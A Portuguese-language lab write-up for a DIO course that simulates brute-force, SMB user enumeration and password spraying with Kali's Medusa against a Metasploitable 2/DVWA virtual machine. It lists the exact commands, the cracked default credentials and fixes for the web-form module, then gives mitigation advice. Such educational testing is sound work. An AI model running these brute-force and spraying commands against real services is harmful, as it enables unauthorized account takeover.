# Simulação de Ataques de Força Bruta com Kali Linux e Medusa

Projeto prático desenvolvido para o desafio da **DIO** com o objetivo de simular cenários controlados de ataques de força bruta, enumeração de usuários e *password spraying* em serviços vulneráveis (FTP, SMB e Web/DVWA), documentando comandos, validações e recomendações de mitigação.

> **Aviso Legal:** Todos os testes descritos neste repositório foram realizados exclusivamente em ambiente de laboratório isolado (rede *Host-Only* no VirtualBox), utilizando máquinas virtuais vulneráveis propositais para fins educacionais.

---

## 1. Ambiente de Laboratório

Configuração em rede interna (*Host-Only*) no Oracle VirtualBox:

| Máquina Virtual | Sistema / Função | Endereço IP |
| :--- | :--- | :--- |
| **Atacante** | Kali Linux | `192.168.56.101` |
| **Alvo** | Metasploitable 2 (inclui DVWA) | `192.168.56.3` |

### Estrutura do Projeto

```bash
mkdir -p ~/projeto-medusa/images
cd ~/projeto-medusa
```

---

## 2. Reconhecimento e Criação das Wordlists

### Teste de conectividade

```bash
ping -c 4 192.168.56.3
```

### Varredura de serviços com Nmap

```bash
nmap -sV 192.168.56.3
```

Principais serviços identificados no alvo:
- `21/tcp` – `vsftpd 2.3.4` (FTP)
- `22/tcp` – `OpenSSH 4.7p1` (SSH)
- `80/tcp` – `Apache httpd 2.2.8` (HTTP / DVWA)
- `139/tcp` e `445/tcp` – `Samba smbd 3.X - 4.X` (SMB)
- Outros serviços expostos: Telnet (`23`), MySQL (`3306`), PostgreSQL (`5432`), VNC (`5900`), Tomcat (`8180`).

### Wordlists utilizadas

```bash
printf "root\nmsfadmin\nuser\nservice\npostgres\nadmin\n" > users.txt
printf "123456\npassword\nadmin\nroot\nmsfadmin\nuser\nservice\npostgres\n" > passwords.txt
```

---

## 3. Cenário 1 – Força Bruta em FTP

### Execução com Medusa

```bash
medusa -h 192.168.56.3 -U users.txt -P passwords.txt -M ftp -t 4
```

### Credenciais encontradas

| Serviço | Usuário | Senha |
| :--- | :--- | :--- |
| FTP (`21/tcp`) | `msfadmin` | `msfadmin` |
| FTP (`21/tcp`) | `user` | `user` |
| FTP (`21/tcp`) | `service` | `service` |
| FTP (`21/tcp`) | `postgres` | `postgres` |

### Validação de acesso

```bash
ftp 192.168.56.3
```

Acesso validado com o usuário `user` (`230 Login successful.`).

---

## 4. Cenário 2 – Enumeração de Usuários e Password Spraying em SMB

### Enumeração com enum4linux

```bash
enum4linux -U 192.168.56.3
```

O servidor permitiu sessão nula (`username ''`, `password ''`) e retornou 35 contas locais do workgroup `WORKGROUP`, incluindo `msfadmin`, `user`, `service`, `postgres` e `root`.

### Password Spraying com Medusa

```bash
medusa -h 192.168.56.3 -U users.txt -p msfadmin -M smbnt -t 4
```

Resultado obtido:
- `ACCOUNT FOUND: [smbnt] Host: 192.168.56.3 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]`

### Validação dos compartilhamentos com smbclient

```bash
smbclient -L //192.168.56.3 -U msfadmin
```

Compartilhamentos listados: `print$`, `tmp`, `opt`, `IPC$`, `ADMIN$` e `msfadmin`.

---

## 5. Cenário 3 – Automação em Formulário Web (DVWA)

Com o DVWA configurado no nível de segurança **`low`** e utilizando o cookie de sessão autenticado:

```bash
medusa -h 192.168.56.3 -U users.txt -P passwords.txt -M web-form \
  -m FORM:"dvwa/vulnerabilities/brute/index.php" \
  -m FORM-DATA:"GET?username=&password=&Login=Login" \
  -m CUSTOM-HEADER:"Cookie: PHPSESSID=SEU_PHPSESSID_AQUI; security=low" \
  -m DENY-SIGNAL:"Username and/or password incorrect."
```

Resultado obtido:
- `ACCOUNT FOUND: [web-form] Host: 192.168.56.3 User: admin Password: password [SUCCESS]`

> **Troubleshooting aplicado:** Durante os testes, foram corrigidos três pontos para o módulo `web-form` funcionar corretamente:
> - Inclusão do prefixo `Cookie: ` em `CUSTOM-HEADER` (sem ele, o servidor retornava `error code 400`).
> - Uso do cookie de sessão válido (`PHPSESSID=...; security=low`) para evitar redirecionamento (`error code 302`).
> - Definição dos parâmetros no formato `FORM-DATA:"GET?username=&password=&Login=Login"`, mantendo apenas o caminho da página em `FORM:`.

---

## 6. Recomendações de Mitigação

- **Política de senhas fortes:** proibir senhas padrão ou iguais ao nome de usuário e exigir comprimento mínimo adequado.
- **Bloqueio de conta e *rate limiting*:** implementar ferramentas como `Fail2Ban`, *account lockout* temporário e atrasos progressivos após falhas de login.
- **Autenticação Multifator (MFA):** reduzir drasticamente o impacto de credenciais vazadas ou descobertas.
- **Desativação de serviços inseguros e legados:** substituir FTP por SFTP/FTPS e desabilitar Telnet, rsh e sessões nulas em SMB.
- **Princípio do menor privilégio e hardening web:** restringir acesso a compartilhamentos administrativos (`ADMIN$`), atualizar versões de serviços e utilizar tokens anti-CSRF e CAPTCHA em formulários de autenticação.
